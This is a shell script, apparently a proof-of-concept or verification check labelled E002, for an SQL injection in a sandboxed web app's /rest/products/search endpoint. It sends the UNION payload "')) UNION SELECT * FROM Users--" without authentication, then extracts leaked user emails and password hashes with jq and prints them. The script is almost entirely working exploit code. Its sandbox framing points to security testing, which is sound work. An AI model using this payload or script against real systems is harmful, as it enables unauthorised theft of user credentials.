#!/bin/sh
# E002 — SQL injection in GET /rest/products/search (unauth, raw-query)
# routes/search.ts:14 interpolates req.query.q into a raw sequelize.query without binding.
# UNION SELECT dumps the Users table (email + password hash) to an unauthenticated caller.
set -u

BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"
EP="$BASE/rest/products/search"

echo "== Baseline: benign search =="
BASE_RESP=$(curl -sS -G "$EP" --data-urlencode "q=apple" -w '\n__HTTP__%{http_code}' 2>/dev/null) || {
  echo "prep: endpoint unreachable"; exit 2; }
BASE_CODE=$(printf '%s' "$BASE_RESP" | sed -n 's/.*__HTTP__//p')
printf '%s\n' "$BASE_RESP" | sed 's/__HTTP__.*//' | head -c 400
echo
echo "baseline HTTP $BASE_CODE"
[ "$BASE_CODE" = "200" ] || { echo "prep: baseline search not 200"; exit 2; }

echo
echo "== Attack: close string+parens, UNION the Users table =="
PAYLOAD="')) UNION SELECT * FROM Users--"
echo "q = $PAYLOAD"
RESP=$(curl -sS -G "$EP" --data-urlencode "q=$PAYLOAD" -w '\n__HTTP__%{http_code}' 2>/dev/null) || {
  echo "attack request failed to reach app"; exit 2; }
CODE=$(printf '%s' "$RESP" | sed -n 's/.*__HTTP__//p')
BODY=$(printf '%s' "$RESP" | sed 's/__HTTP__.*//')
echo "attack HTTP $CODE"
printf '%s\n' "$BODY" | head -c 1500
echo

# Via SELECT *, Users columns land in Products positions: email -> .name, password -> .description.
LEAK=$(printf '%s' "$BODY" | jq -r '.data[]? | select((.name|type=="string") and (.name|test("@"))) | "email="+(.name)+"  passwordHash="+((.description|tostring))' 2>/dev/null)

if [ -n "$LEAK" ]; then
  echo
  echo "VULNERABLE: unauthenticated UNION injection dumped the Users table:"
  printf '%s\n' "$LEAK"
  exit 0
fi

echo
echo "No Users rows returned — payload treated as literal (defense held)."
exit 3
